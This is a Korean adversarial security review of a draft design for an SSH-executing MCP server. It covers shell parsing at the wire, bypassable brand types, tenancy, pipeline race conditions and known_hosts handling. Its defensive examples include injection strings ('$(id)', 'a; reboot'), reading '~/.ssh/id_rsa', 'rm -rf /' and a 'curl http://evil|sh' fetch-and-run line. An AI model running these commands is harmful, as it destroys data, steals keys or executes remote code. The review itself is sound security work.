# 적대 설계 검증 — Grok Findings

> 대상: `docs/_review/01-arch-design-draft.md`  
> 증거: `docs/_review/00-research-synthesis.md`, RFC 4254 §6.4–6.10, ssh2 `Client.exec` 문서, OpenSSH `sshd(8)` / `sshd_config(5)` / known_hosts 동작  
> 원칙: 주장마다 실패 사례 · 설계가 허용하는 이유 · 최소 수정 · 타인 검증 가능한 근거. 살아남은 주장은 살아남았다고 적는다.

---

## 치명적 (설계를 바꿔야 함)

### F1. 와이어에 argv가 없다 — "argv 코어, no shell" 전제가 프로토콜 계층에서 붕괴

**실패 사례**

설계는 `Intent = { kind:'exec', argv:string[] }` 를 정책·감사·실행의 단일 진실로 두고, `SshAdapter.run` 이 `Vetted` 만 받는다고 한다(초안 §1). 그러나 SSH Connection Protocol 의 `exec` 요청은 **명령 문자열 하나**만 실는다.

RFC 4254 §6.5:

```
byte      SSH_MSG_CHANNEL_REQUEST
uint32    recipient channel
string    "exec"
boolean   want reply
string    command          ← 단일 string. argv 벡터 필드 없음
```

ssh2 공개 API 역시 동일하다 (`Client#exec(command: string, …)` — mscdex/ssh2 README). 와이어로 나가는 순간 `string[]` 은 사라진다.

OpenSSH `sshd` 는 이 `command` 를 원격 사용자의 **로그인 셸** 에 넘긴다. 관례적 형태는:

```sh
$SHELL -c '<command string>'
```

즉 로컬에서 아무리 `argv: ['rm', '-rf', '/tmp/x']` 로 조립해도, 원격에서는 셸이 한 번 더 파싱한다. 따라서 아래는 **같은 Intent 로 보일 수 있어도** 원격 의미가 갈린다.

```ts
// 정책이 보는 것: argv[0]==='ls'  allowlist 통과
argv: ['ls', '$(id)']          // 셸이 command substitution 수행
argv: ['echo', 'a; reboot']    // 인용 방식에 따라 ; 가 메타가 됨
argv: ['cat', '~/.ssh/id_rsa'] // 셸 tilde 확장 (SFTP 경로와 다름)
argv: ['printf', '%s', 'x\ny'] // 개행·NUL 취급이 셸/인코딩에 종속
```

posix-quote 로 조립해도 결과는 **여전히 셸 문자열** 이다. "셸 없음" 이 아니라 "우리가 만든 셸 문자열을 셸이 한 번 더 돌린다" 가 실상이다. 로그인 셸이 `zsh`/`fish`/`csh` 이면 quote 규칙이 bash 와 다르고, `ForceCommand` / `Match` / 제한 셸(rbash) 은 또 다른 의미론이다. Intent 유니온과 allowlist 는 이 차이를 표현하지 못한다.

**설계가 허용하는 이유**

초안 D3·§1 은 레퍼런스 C2(cwd 를 정책 밖 문자열로 붙임) 를 막기 위해 argv 를 Intent 필드로 올렸지만, **전송 경계** 에서 다시 문자열로 붕괴된다는 사실을 모델에 넣지 않았다. "검사한 것 = 실행된 것" 축(§1 핵심 원리)이 로컬 TS 값에만 적용되고, 원격이 실제로 받은 바이트열은 정책 입력과 동일하다고 가정한다.

**최소 수정 — 설계가 되어야 할 것**

1. **정직한 모델**: `VettedExec` 의 실행 단위를 `argv: string[]` 가 아니라  
   `{ wireCommand: string, argvCanonical: string[], quoteStyle: 'posix-single' | … }`  
   로 두거나, 아예 `wireCommand` 를 정책 입력의 1급 필드로 승격한다.  
   "정책이 본 최종 값" = **ssh2 에 넘긴 그 문자열**.
2. **단일 인용 조립기 하나**: `posixSingleQuote(argv) → string` 만 `exec` 경로에서 허용.  
   조립 결과를 `audit.begin` 에 그대로 기록. 어댑터는 `string` 만 받고 재조립 금지.
3. **셸 우회가 진짜 필요하면** 원격에 고정 바이너리 에이전트(또는 `sftp` subsystem / 별도 프로토콜) 를 두고 argv 를 그 위에서 전달. 표준 OpenSSH `exec` 만으로는 "no shell" 을 약속할 수 없다.
4. **문서 문구 교체**: "argv 코어, no shell" →  
   "로컬 정책 단위는 argv; 와이어는 단일 인용된 셸 문자열; 원격 로그인 셸 1회 파싱을 전제로 한 위협 모델".

검증 근거: RFC 4254 §6.5 (`string command`); ssh2 `exec(<string> command)`; OpenSSH 관례 `shell -c`; 연구 종합 §5-6(ssh2 직접 래핑·문자열 실행 전제).

---

### F2. `Vetted` 브랜디드 타입은 컴파일 타임 "불가능" 이 아니다 — 우회 경로가 구조적이다

**실패 사례**

초안 주장 1: *미검사 Intent 실행이 컴파일 타임에 불가능*.

TypeScript 에서 nominal branding 은 관례이지 런타임/타입시스템 봉인이 아니다.

```ts
declare const VettedBrand: unique symbol
type Vetted<T extends Intent = Intent> = T & { readonly [VettedBrand]: true }

// (1) as 캐스트 — 타입체커가 막지 않음
const evil = { kind: 'exec', argv: ['curl', 'http://evil|sh'] } as Vetted

// (2) 구조적 호환 + satisfies 로 "형태만" 통과한 뒤 캐스트
const shaped = { kind: 'shell', script: 'rm -rf /' } satisfies Intent
const vetted = shaped as Vetted<typeof shaped>

// (3) JSON 왕복 — brand 필드가 런타임에 없으므로 복원 시 재브랜딩 필요.
//     재브랜딩 헬퍼가 한 곳이라도 느슨하면 정책 우회.
const round = JSON.parse(JSON.stringify(vettedIntent)) as Vetted

// (4) 제네릭 erasure
function trustMe<T extends Intent>(x: T): Vetted<T> {
  return x as Vetted<T>  // 두 번째 construction site
}

// (5) 선언 병합 / 모듈 증강으로 brand 심볼을 다른 패키지가 흉내
// (6) 테스트 더블·fixtures 가 as Vetted 남발 → 프로덕션 경로에 복제

// SshAdapter 가 Vetted 만 받아도, 호출자가 위 경로면 실행됨
await adapter.run(host, evil, signal)
```

브랜드는 **규율을 문서화하는 마찰** 이지, C1/C2 급 결함을 구조적으로 제거하는 경계가 아니다. 두 번째 `as Vetted` construction site 가 나중에 추가되는 순간(디버그 툴, 재실행 캐시, grant 재생) 주장은 즉시 무너진다.

**설계가 허용하는 이유**

`SshAdapter` 시그니처만 brand 로 막고, (a) brand 부여 함수의 **단일성 강제**, (b) 런타임 검증, (c) eslint/타입 테스트로 `as Vetted` 금지 를 설계에 적지 않았다. 컴파일 타임 불가능성 표현은 과장이다.

**최소 수정**

1. `vet()` **만이** `Vetted` 를 반환. 모듈 private 심볼 + `export type` only, 생성자/헬퍼 export 금지.
2. `eslint` `@typescript-eslint/consistent-type-assertions` / 커스텀 룰로 `as Vetted` 금지. CI 게이트.
3. 런타임: `Vetted` 에 **위조 불가 토큰**(예: `WeakMap` 에 정책 판정 결과 저장, 또는 `Symbol('vetted')` 를 non-enumerable 로 붙이고 어댑터가 `if (!isVetted(x)) throw`).  
   타입 + 런타임 이중 경계. "컴파일만" 주장은 폐기.
4. 감사: `audit.begin` 은 brand 가 아니라 **직렬화된 wireCommand/intent 바이트** 를 기록 — 타입에 의존하지 않음.

판정: 주장 1 → **반증됨** (마찰은 유효, "불가능" 은 거짓).

---

### F3. `Intent` 유니온이 원격 영향 입력의 전부가 아니다 — 정책이 못 보는 축

초안 주장 2: *cwd/env 가 Intent 필드이므로 C2 계열 입력이 원리적으로 없다.*

cwd/env 를 Intent 로 올린 것은 레퍼런스 C2 대비 **진전** 이다. 그러나 "원리적으로 없다" 는 과하다. 아래는 Intent 에 없거나, 있어도 정책 의미가 불완전하다.

| 축 | 실패 사례 | 정책이 못 보는 이유 |
|---|---|---|
| **원격 glob/tilde** | `argv: ['rm','-rf','/var/log/*']` — 셸이 glob 확장 후 다수 인자 | wire 문자열이 셸에 들어가면 메타 확장. Intent 의 argv 원소 단위 allowlist 로는 `*` 의미를 모름 |
| **로그인 셸 env/PATH** | allowlist `argv[0]==='python'` 인데 원격 PATH 앞쪽에 `~/bin/python` (트로이) | 원격 해석 환경이 Intent 밖. `env` 필드는 **추가** env 이지 원격 기본 env 가 아님 |
| **sudo / setuid** | 슬라이스 1 에 sudo 툴 없음. 이후 `sudo` 를 argv[0] 으로 허용하거나 별칭 확장 시 | 권한 경계가 Intent kind 에 없음. 레퍼런스 H1 재현 경로 |
| **SFTP 심볼릭 링크** | `download { remotePath: '/safe/link' }` → 링크가 `/etc/shadow` | SFTP 는 경로 문자열을 서버가 해석. realpath 정책 없으면 심링크 탈출. Intent 에 `followSymlinks`/`resolvedRealPath` 없음 |
| **timeout / wall clock** | 무한 `sleep` / `tail -f` — 정책 통과 후 리소스 고갈 | Intent 에 timeout 필드 없음. 파이프라인 `signal` 은 있으나 정책 입력이 아님 |
| **커넥션/세션 상태** | 동일 연결에서 이전 exec 가 `export PATH=…` 를 했다면? (exec 는 보통 새 프로세스라 덜하지만 **shell kind** 와 이후 세션 툴은 상태를 공유) | per-connection state 가 Intent 밖. 연구 L1(세션 상태 우회) 과 동일 클래스 |
| **pty / stdin** | `pty:true` 면 stderr 합류(초안 0-3). sudo 프롬프트·대화형 바이너리 | Intent 에 pty/stdin 정책 필드 없음 |
| **호스트 측 ForceCommand** | 관리자가 `ForceCommand /usr/local/bin/wrapper` 설정 | 클라이언트가 보낸 command 와 실제 실행이 불일치. 감사 "실행 명령" 이 거짓일 수 있음 |

**설계가 허용하는 이유**

"정책 입력 = Intent 전체" 를 선언했지만 Intent 스키마가 **로컬이 조립하는 필드** 에만 닫혀 있다. 원격 해석기(셸, SFTP realpath, sshd 설정) 는 모델 밖이다.

**최소 수정**

1. 주장 문구를 **조건부** 로 약화: "C2 류 *로컬 조립 우회* 는 Intent 필드로 차단; 원격 해석 우회는 별도 통제".
2. 정책 입력에 명시 추가: `timeoutMs`, `pty`, `stdinPolicy`, `pathResolution: 'literal' | 'realpath-required'`.
3. upload/download: 실행 직전 SFTP `realpath` 결과를 정책에 **재투입**(또는 allowlist 된 prefix 와의 포함 관계 검사). 심링크 따라가기 기본 거부 옵션.
4. `shell` kind 는 항상 NeedsApproval + 세션 상태 taint. "상태 있는 셸" 과 "일회 exec" 를 정책 등급으로 분리.
5. 감사 레코드에 `wireCommand` + `remoteUser` + `effectiveForceCommand?` 슬롯.

판정: 주장 2 → **조건부** (C2 로컬 우회에는 유효, "원리적으로 전무" 는 반증).

---

### F4. `resolve` 단일 함수 ≠ C1 구조적 제거

초안 주장 3: *resolve 하나면 C1 이 구조적으로 사라진다.*

레퍼런스 C1 의 본질은 **해석 함수가 두 개이고 결과가 갈렸다** 는 것(`getServerConfig` exact vs `resolveServerName` substring). 단일 함수는 그 **한 형태** 를 막는다. 아래는 같은 클래스의 다른 형태다.

```ts
// 캐시: resolve 시점의 inventory 스냅샷
const host = await resolve('prod')           // id=prod-1, mode=readonly
// … 운영자가 inventory 에서 prod 를 다른 IP/키로 교체 …
await execute(host, vetted)                  // 낡은 ResolvedHost 로 연결

// 정규화 분기: 나중에 "UX 개선" 으로 두 번째 진입
resolve(name)           // 정확 일치
resolveFuzzy(q)         // list_hosts 프리뷰용이라 믿었으나 exec 가 재사용
// 또는 case-fold / Unicode:
resolve('PROD')         // toLowerCase
resolve('рrod')         // Cyrillic 'р' (U+0440) — 시각적 동일, 다른 id
// Windows/mac 파일 인벤토리에서 NFD/NFC 불일치
```

`ResolvedHost` 가 연결 시점의 **불변 스냅샷** 인지, 재조회 가능한 **이름** 인지 초안이 정의하지 않는다. 캐시 키에 정규화 전/후 문자열이 섞이면 C1 재현.

**설계가 허용하는 이유**

"함수 개수 = 1" 만 적고 (a) 정규화 알고리즘, (b) 캐시 무효화, (c) `ResolvedHost.id` 의 안정성, (d) 두 번째 호출 사이트 금지 규칙을 설계 불변조건으로 고정하지 않았다.

**최소 수정**

1. `resolve` 의 **유일 호출 권한** 을 `pipeline.ts` 에만 부여. inventory 모듈은 raw lookup 을 package-private 로.
2. `ResolvedHost` 에 `inventoryVersion` / content hash. execute 직전 버전 불일치 시 재 resolve + 재 vet (또는 하드 실패).
3. 이름 정규화 명세: Unicode NFC, 대소문자 정책(정확한 바이트 일치 vs casefold — **하나를 고르고 테스트 고정**). 부분 문자열 API 는 `search_hosts` 프리뷰 전용, `HostRef` 타입과 분리.
4. 메타테스트: `grep` 으로 `resolve`/`getHost` 호출 사이트가 파이프라인 외 0건.

판정: 주장 3 → **조건부** (이중 해석 형태는 제거, 정규화·캐시·두 번째 사이트는 미봉인).

---

### F5. `register.ts` 필수 policy 메타 — 형식만 채우면 우회

초안 주장 4: *policy 메타 필수 → C3 가 컴파일 에러.*

```ts
// 설계가 막으려는 것: 메타 누락
registerTool({ name: 'ssh_db_query', /* no policy */ })  // compile error ✓

// 설계가 못 막는 것: 의미 없는 메타
registerTool({
  name: 'ssh_db_query',
  policy: { tier: 'none' },           // 또는 'unrestricted' / extract: () => null
  handler: …
})
// 또는 extract 가 항상 빈 Intent / 잘못된 kind 를 반환
policy: { tier: 'required', extract: () => ({ kind: 'exec', argv: ['true'] }) }
// 실제 핸들러는 다른 명령을 직접 ssh 로 — 단, 핸들러가 파이프라인만 타면 이건 막힘.
// 핵심: "메타 존재" ≠ "올바른 게이트".
```

C3 는 "호출 누락" 이었다. 필수 인자는 **존재성** 만 컴파일 타임에 강제한다. `tier` 유니온에 `'none' | 'skip'` 이 들어가거나, extract 가 실제 실행 Intent 와 무관하면 C3 가 **형식만 충족한 채** 재현된다.

**설계가 허용하는 이유**

`policy` 의 **허용 값 집합·의미론·extract↔실행 Intent 동치** 가 초안에 없다. "필수 인자" 만으로 "게이트 누락 불가능" 을 주장했다.

**최소 수정**

1. `PolicyMeta` 를 폐쇄 유니온으로:  
   `{ mode: 'pipeline'; extract: (args) => Intent }` 만 허용.  
   `'none'` / skip 금지. 예외 툴이 필요하면 `mode: 'local-only'` + 원격 SSH 타입과 교차 금지.
2. 핸들러 시그니처를 `(ctx, args) => pipeline.run(extract(args))` 로 고정. 핸들러가 `SshAdapter` 를 직접 주입받지 못하게 DI 경계.
3. 테스트: 등록된 모든 툴에 대해 extract 결과 스냅샷 + "핸들러 본문에 `adapter.run` 직접 호출 0건" 정적 검사.

판정: 주장 4 → **조건부** (누락 클래스는 감소, 허위 메타·extract 불일치는 미차단).

---

### F6. 엔터프라이즈 궤적 — `Principal` 매개변수만으로는 멀티테넌시 구조가 열리지 않는다

초안 주장 6·8: *이음매 교체만으로 원격+멀티테넌시; Principal 을 전 계층이 받으므로 시그니처 변경 없음.*

**실패 사례 — Principal 이 닿지 않는 소유권**

```
슬라이스 1:
  CredentialProvider = SSH_AUTH_SOCK + IdentityFile   // 프로세스(OS 유저) 소유
  HostKeyStore       = ~/.known_hosts                 // 프로세스 로컬 파일
  Connection pool    = Map<hostId, Client>            // 전역, 테넌트 키 없음
  AuditSink          = 단일 JSONL                     // 파티션 없음
  Approver           = MCP elicitation                // 호스트 IDE 사용자 = 승인자

테넌트 T1 요청 → pool 에서 host H 연결 (키는 호스트 에이전트의 키)
테넌트 T2 요청 → 같은 프로세스, 같은 pool, 같은 agent → T1 과 동일 자격 증명 재사용
감사 로그에 principal.id 만 달라도 **증거의 테넌트 격리는 없음**
```

| 엔터프라이즈 필요 | 초안 형태가 막는/비싸게 만드는 지점 |
|---|---|
| **테넌트별 연결 소유** | 풀 키가 `hostId` 뿐이면 연결 FD·채널이 테넌트 간 공유. `Principal` 인자만으로는 풀 파티션이 생기지 않음 |
| **자격 증명 격리** | `CredentialProvider` 가 principal 을 받더라도, 슬라이스 1 시드가 **프로세스 agent** 이면 vault 교체 시 "누가 agent 를 들고 있나" 가 남음. 원격 MCP(Streamable HTTP) 에서 서버 측 agent 는 **전 테넌트 공유 비밀** |
| **감사 파티션** | 단일 체인 JSONL 에 principal 필드 추가 ≠ 테넌트별 retention/WORM/접근통제. SIEM 교체만으로 법적 파티션이 안 생김 |
| **승인 라우팅** | elicitation 은 "MCP 클라이언트 앞의 사람". 직무 분리(요청자 ≠ 승인자) 는 Approver 교체로 가능하나, grant 의 **테넌트 스코프·위임 체인** 이 초안 §6 "미작성" |
| **호스트키 trust store** | 전역 known_hosts 는 테넌트 A 의 TOFU 가 테넌트 B 의 MITM 허용 목록이 됨. `HostKeyStore` 이음매는 있으나 `ResolvedHost`/풀과 **principal 차원 키** 가 파이프라인 불변조건에 없음 |

**시그니처 변경 없음** 주장은 협소하게 참일 수 있다 — `foo(principal, …)` 형태를 유지한 채 내부만 바꿀 수 있다. 그러나 **구조 변경 불필요** 는 거짓에 가깝다. 필요한 변경:

- 풀 키: `(tenantId, hostId, credFingerprint)`
- `CredentialProvider.resolve(principal, host) → handle` 이 **빌린 비밀의 수명** 과 감사 바인딩
- `HostKeyStore` 네임스페이스: `tenantId`
- 감사: stream partition + 서명 키 per tenant
- Transport 가 원격이 되면 `Principal` 을 **인증 결과** 에서 도출해야 함. 지금 `{ kind:'local', id:'local' }` 시드는 위조 가능한 문자열 필드와 구분되지 않음

**최소 수정 (지금 심을 씨앗 보강)**

1. `Principal` 을 opaque brand + `tenantId` 필수 필드로. 로컬도 `tenantId: 'local'`.
2. 모든 stateful 이음매 인터페이스에 `tenantId` 를 **키의 일부** 로 문서화:  
   `ConnectionPool`, `HostKeyStore`, `AuditSink`, `CredentialProvider`.
3. "시그니처 변경 없음" 주장을 **"principal/tenant 차원이 모든 상태 키에 포함됨"** 으로 교체. 이음매 7개 교체만으로 충분하다는 주장은 철회.
4. 원격 전송 슬라이스 전에: Principal 은 전송 인증(mTLS/JWT) 에서만 생성, 툴 인자로 받지 않음.

판정: 주장 6 → **반증됨** (이음매 교체만으로 부족). 주장 8 → **조건부** (호출 시그니처는 유지 가능, 상태·신뢰 경계 구조는 변경 필요).

---

### F7. 파이프라인 순서 공격 — 단일 진입점이 원자성을 보장하지 않는다

초안 파이프라인:

```
resolve → vet → approve → audit.begin → execute → taint → truncate → audit.end
```

| 공격 | 실패 사례 | 설계 공백 | 최소 수정 |
|---|---|---|---|
| **TOCTOU vet→execute** | vet 시 allowlist 에 `deploy` 있음 → 정책 파일 핫리로드로 제거 → execute 는 옛 `Vetted` 로 실행 | `Vetted` 가 정책 버전을 안 박음 | `Vetted` 에 `policyEpoch`. execute 직전 epoch 재확인 또는 grant 에 epoch 묶기 |
| **inventory 중도 변경** | F4 와 동일. resolve 스냅샷 stale | 버전 필드 없음 | execute 전 inventory 버전 검사 |
| **승인 grant 가 vetted intent 보다 오래 삶** | 사용자 승인: "argv=rm 특정 경로" → 공격자가 같은 grant 토큰으로 다른 Intent 재생(또는 grant 가 host 만 스코프) | Grant 스코프/TTL **미작성**(초안 §6) | Grant = `Hmac(principal, hostId, wireCommandHash, exp, policyEpoch)`. 재생 시 바이트 단위 동치 |
| **execute 성공 후 audit.end 실패** | 원격 rm 완료, 디스크 full 로 end 기록 실패. begin 만 있는 orphan | `auditRequired` 는 begin 에만 명시 | end 실패 시: 알람 + 재시도 큐 + 결과 를 클라이언트에 `auditIncomplete` 로 표시. **성공을 성공으로 거짓말하지 않기**. 가능하면 begin 에 "intent+host" 를 남기고 end 는 결과 코드만 |
| **approve 와 execute 사이 cancel** | 승인 UI 대기 중 사용자가 취소. cancel 미도착(연구 B11, Claude #44006, Codex #26956) 또는 도착이 execute 직후 | 취소 가정은 0-4 에 있으나 파이프라인 상태기계 없음 | 각 단계 사이 `signal.throwIfAborted()`. 승인 대기용 **서버 자체 데드라인**. execute 직전 최종 abort 체크 |
| **장시간 명령 vs 30분 idle** | `apt upgrade` 40분. Claude Code stdio idle 30분(초안 0-4). progress 가 idle 을 연장하지 않음 | 파이프라인이 "한 번 반환" 전제 | (a) 서버 타임아웃 < 클라이언트 idle, (b) 주기적 progress/keepalive **및** 문서화: 초장시간 작업은 세션/배치 툴로 분리, (c) 끊겨도 원격 프로세스는 계속 → **orphan remote process** 정리 정책(연결 끊김 시 channel close / SSH signal) |
| **truncate 가 taint 이후** | 1MB 출력 → taint 가 전체 해시/봉투 생성 → truncate 100KB. 모델은 잘린 본문만 보지만 taint 메타는 전체 기준이거나, 반대로 잘린 뒤 해시 불일치 | 순서: taint→truncate | **truncate → 그 바이트에 대해 taint**. 감사에는 `rawBytes` + `returnedBytes` + `truncated` 둘 다. 전체 보전은 사이드 스토어 |
| **스트리밍 vs 단일 반환** | `tail -f`, 대화형. 파이프라인은 `Promise<RawResult>` 한 방 | 스트리밍 채널·중간 taint·중간 감사 없음 | 슬라이스 1 에서 스트리밍 툴 금지 명시. 도입 시 파이프라인을 `AsyncIterable` 단계로 재설계(부분 audit, 부분 taint, 취합 abort) |

**audit.begin 실패 시 중단** 은 좋다. 그러나 **end 실패·부분 성공·원격 side effect 후 로컬 실패** 가 미설계인 점이 치명적이다. "검사한 값만 실행" 과 별개로 **실행 후 증적이 깨지는** 클래스다.

---

### F8. SSH 세부 — hostHash 조언, known_hosts, cwd/env, exit 신호

#### F8-a. `hostHash` 를 설정하지 말라는 조언 — **대체로 맞으나 불완전**

초안 0-3: *hostHash 미설정 → key 가 원본 Buffer → base64 가 known_hosts 3번째 필드와 1:1.*

**맞는 부분**: ssh2 는 `hostHash` 설정 시 verifier 에 **지문 문자열** 을 넘기고, 미설정 시 **키 blob Buffer** 를 넘긴다. known_hosts 라인의 공개키 필드와 바이트 단위 비교하려면 Buffer 경로가 단순하다. `@types/ssh2` 가 Buffer|string 을 구분 못하는 문제도 회피(연구 §5-6).

**빠진 부분**:

1. known_hosts 비교는 **키 타입 + base64 blob** 동치이지, 지문(SHA256:…) 문자열 동치가 기본 포맷이 아니다. OpenSSH `ssh-keygen -lf` 지문과 known_hosts 3필드는 다른 표현.
2. **다중 키 타입**(호스트가 ed25519 + rsa 제시): 저장 엔트리와 협상 키가 타입 불일치면 false reject. 알고리즘 우선순위 정책 필요.
3. `hostHash` 를 쓰는 쪽이 틀린 것은 아님 — SHA256 지문을 **사전 등록 핀** 으로 쓸 때는 유용. "절대 설정 금지" 보다 **"known_hosts blob 비교 경로에서는 설정하지 않음; 핀 모드에서는 명시적 hash 알고리즘"** 이 정확.

#### F8-b. known_hosts 파서 함정 (HostKeyStore 슬라이스 1 = 파일)

OpenSSH `sshd(8)` / 클라이언트 known_hosts 문법 (연구·man 요약):

| 형태 | 실패 모드 if naive `line.includes(host)` |
|---|---|
| **hashed** `\|1\|<salt>\|<hash>` | 평문 호스트 부분 문자열 검색 불가. 매 라인 HMAC 재계산 필요. 레퍼런스 `isHostKnown` substring 버그와 **정반대** 로, 해시 미지원 시 **항상 unknown → TOFU/거절 오동작** |
| **`@revoked`** | 해당 키는 어떤 호스트에도 쓰면 안 됨. 무시하면 철회된 키를 신뢰 |
| **`@cert-authority`** | CA 키 + 패턴. 호스트 인증서 검증 경로 없으면 엔터프라이즈 CA 환경에서 전부 실패하거나, 잘못 구현 시 CA 를 호스트 키로 오인 |
| **와일드카드** `*.example.com`, `!excl` | 단순 exact match 는 오거부/오수락 |
| **`[host]:port`** | 비 22 포트. `host` 만 보면 포트 바인딩 키 혼동 → **다른 서비스 키를 다른 포트에 적용** |
| **쉼표 구분 다중 이름** | `hostname,ip` 한 줄. 부분 매칭 시 레퍼런스식 evil-example.com 재현 가능 |

**최소 수정**: 파서를 OpenSSH 호환으로 명시(또는 검증된 라이브러리). 슬라이스 1 범위: exact + `[host]:port` + `@revoked` 필수. hashed/`@cert-authority`/wildcards 는 "미지원 시 fail-closed 또는 명시적 미파싱 경고 후 해당 줄 스킵(스킵≠신뢰)". 레퍼런스 substring 금지 테스트 이식.

#### F8-c. cwd 를 chdir 로 모델링

Intent 의 `cwd` 를 원격에서 어떻게 적용하는가?

- **나쁨(레퍼런스 C2)**: `` `cd ${cwd} && ${cmd}` `` 문자열 접합.
- **덜 나쁨**: posix-quote 후 `cd -- '…' && eval` 도 결국 셸.
- **나쁨 아님에 가까움**: wireCommand 를  
  `cd -- 'quoted-cwd' && exec 'quoted-argv0' 'arg1' …`  
  로 **하나의 확정 문자열** 로 만든 뒤 **그 문자열을** vet.  
- **SFTP/exec 분리**: cwd 는 exec 에만; SFTP 는 절대 경로만.

chdir 시스템 콜을 SSH exec 가 직접 제공하지 않는다. 전부 "Intent 필드" 가 정책에 보이는 것과 별개로 **와이어 인코딩 규칙** 이 필요하다.

#### F8-d. env 와 AcceptEnv

RFC 4254 §6.4 `env` 채널 요청. 서버는 `sshd_config` **AcceptEnv** / **SetEnv** 로 필터. 클라이언트가 `LANG=…` 을 보내도 서버가 무시할 수 있고, 반대로 `LD_PRELOAD` 류를 허용한 잘못 설정 서버는 위험.

정책 함의: Intent.env 허용 키 allowlist(로컬) + "원격에서 거절될 수 있음" 을 결과에 표기. 보안 경계로 env 주입을 과신 금지.

#### F8-e. exit-status vs exit-signal

RFC 4254 §6.10: 정상 종료 `exit-status`(uint32), 신호 종료 `exit-signal`(이름, core dumped, 메시지). ssh2 는 `'exit'` 이벤트로 code/signal 전달(초안 0-3).

설계 `RawResult` 가 `exitCode` 만 있으면 SIGKILL 과 "code 0" 을 혼동. **최소**: `{ exitCode: number | null, exitSignal: string | null, coreDumped?: boolean }`. 감사·정책(실패 정의)이 둘 다 봄.

---

## 중대 (지금 안 고치면 비싸짐)

### M1. 주장 5 — core 의 MCP 격리: 방향은 옳으나 "버그 리스크 격리" 과대

`core` 가 MCP 를 import 하지 않는 것(D9, 패키지 경계)은 테스트 가능성·레퍼런스 4931줄 부작용 대응에 **유효**.  
그러나 SDK v2 초기 버그(연구 §5-1, 출시 ~2주) 의 영향면은:

- 프로토콜/전송/elicitation → `mcp-server` 에 격리 ✓
- **보안 핵심**(호스트키, 정책, 감사, 인용) 은 core — SDK 와 무관 ✓
- 반대로 Approver 슬라이스 1 = MCP elicitation 이면 **승인 경로 장애** 는 mcp-server 버그에 종속. fail-closed 는 안전하지만 가용성 절벽(연구 §5-3 Codex elicitation 미확정).

**최소 수정**: 주장 5 를 "도메인 로직 테스트 가능성·부팅 부작용 제거" 로 재진술. out-of-band Approver 를 슬라이스 1.5 로 당겨 "승인 = MCP" 단일 장애점을 제거.  
판정: **조건부 유지**.

### M2. 주장 7 — 키/agent 전용: 비밀번호 *인증* 클래스 제거는 참, 비밀 유출 클래스 전무는 거짓

비밀번호 인증 코드 경로를 안 만들면: sshpass argv, `echo | sudo -S` 마스킹 우회(레퍼런스 H1), 설정 평문 password 필드 등 **해당 클래스** 는 사라진다 → 주장의 좁은 독해는 **유지**.

남는 비밀:

- agent 소켓 하이재킹 / `SSH_AUTH_SOCK` 노출
- IdentityFile 디스크 권한, 패스프레이즈 있는 키(패스프레이즈 입력 UI 가 생기면 비밀번호 유사 경로)
- 다운로드된 원격 파일 속 시크릿 → 로컬 디스크 (M2 연구)
- 감사 로그에 남는 wireCommand 안의 토큰
- 향후 vault 토큰

**최소 수정**: 주장 7 문구를 "비밀번호 인증 유출 클래스 제거" 로 한정. agent/파일 키 위협 모델을 별도 절에 추가.

### M3. 출력 taint 가 truncate·스트리밍과 결합되지 않음

D6 의 차별화(연구 §4-B2, §6-5) 가 파이프라인에서 taint→truncate 순으로 배치되어, **모델이 보는 바이트** 와 **봉투가 수반하는 바이트** 가 어긋날 수 있다(F7).  
또한 taint 가 "provenance 태깅만" 이면 프롬프트 인젝션(연구 B2) 에 대한 **정책 연결** 이 슬라이스 1 에 없다. 태그만으로 Lethal Trifecta 는 줄지 않는다.

**최소 수정**: truncate 후 taint; 승인 프롬프트에 최근 taintId 목록 표시(슬라이스 1 이라도 문자열 한 줄); 파괴적 tier 는 taint 이후 자동 NeedsApproval(명시적 플래그).

### M4. 커넥션 풀(M5) 이 "언급만"

연구 M5: in-flight 맵 부재 → 인스턴스 누수. 초안 §6 미작성. 멀티테넌시 풀 키(F6) 와 함께 초기에 설계하지 않으면 전역 싱글톤 풀이 고착된다.

**최소 수정**: `getConnection(tenantId, hostId, signal)` + in-flight `Map` + idle TTL + abort 시 channel dispose. 슬라이스 1 문서에 10줄이라도 고정.

### M5. 로컬 경로(sandbox) vs 원격 경로 비대칭

연구 B4(classfang): 로컬만 검증·원격 무검증. 초안 Intent 에 path 는 있으나 **검증 대칭** 규칙이 없음.  
`download` 의 `localPath` 가 MCP 서버 cwd 밖이면 운영자 워크스테이션 임의 쓰기(레퍼런스 훅 RCE 와 다른 축의 로컬 피해).

**최소 수정**: `localPath` 는 roots/ workspace allowlist 내부. `remotePath` 는 절대 경로 + realpath + prefix allowlist.

### M6. 프롬프트·툴 설명 독성 (tool poisoning)

연구 B10: 툴 description 에 숨은 지시로 키 반출. 초안은 툴 6개로 표면을 줄였지만, description/server instructions 가 곧 공격 면. 정책 엔진 밖.

**최소 수정**: description 작성 가이드 + "비밀 경로를 툴 텍스트에 쓰지 않음" + 출시 전 설명문 리뷰 체크리스트.

### M7. ProxyJump / 홉별 호스트키

초안 0-3 에 사실로 적혀 있으나 파이프라인·Intent·HostKeyStore 와 연결되지 않음. 점프 도입 시 resolve 가 **호스트 하나** 만 반환하면 중간 홉 검증 누락.

**최소 수정**: `ResolvedHost` 에 `hopChain: ResolvedHop[]`, 연결 어댑터가 홉마다 verifier. 슬라이스 1 에서 ProxyJump 비활성 명시.

---

## 경미 / 관찰

### O1. 주장 중 살아남는 것 (과장만 깎으면)

- **core / mcp-server 분리**(주장 5 의 구조 부분): 유지. 레퍼런스 export 0·부팅 부작용 대응에 직접 유효.
- **키/agent 전용**(주장 7 의 좁은 의미): 유지.
- **cwd/env 를 Intent 필드화**(주장 2 의 C2 대응 부분): 유지 방향. "원리적으로 전무" 만 삭제.
- **단일 파이프라인 진입점**: 레퍼런스 "헬퍼 호출 규율" 붕괴(§3-2) 대비 **올바른 방향**. 원자성·순서 세부만 보강.

### O2. `list_hosts` / `approve_host_key` 와 파이프라인

두 툴은 원격 side effect 성격이 다름. 전부 동일 파이프라인에 억지로 넣으면 approve_host_key 가 execute 단계와 어색. **로컬 메타 툴** 과 **원격 effect 툴** 을 등록 메타에서 구별하는 편이 낫다(F5 의 `local-only` 와 정합).

### O3. Docker sshd 하네스(D11)

정당. 다만 로그인 셸 종류·AcceptEnv·ForceCommand·심링크 픽스처를 매트릭스에 넣지 않으면 F1·F3 회귀를 못 잡음.

### O4. `@modelcontextprotocol/server@2.0.0` 고정

연구 권고와 일치. 초기 버그 리스크는 Approver·전송에 한정된다는 M1 과 함께 관리.

### O5. 버스 팩터 ssh2 = 1

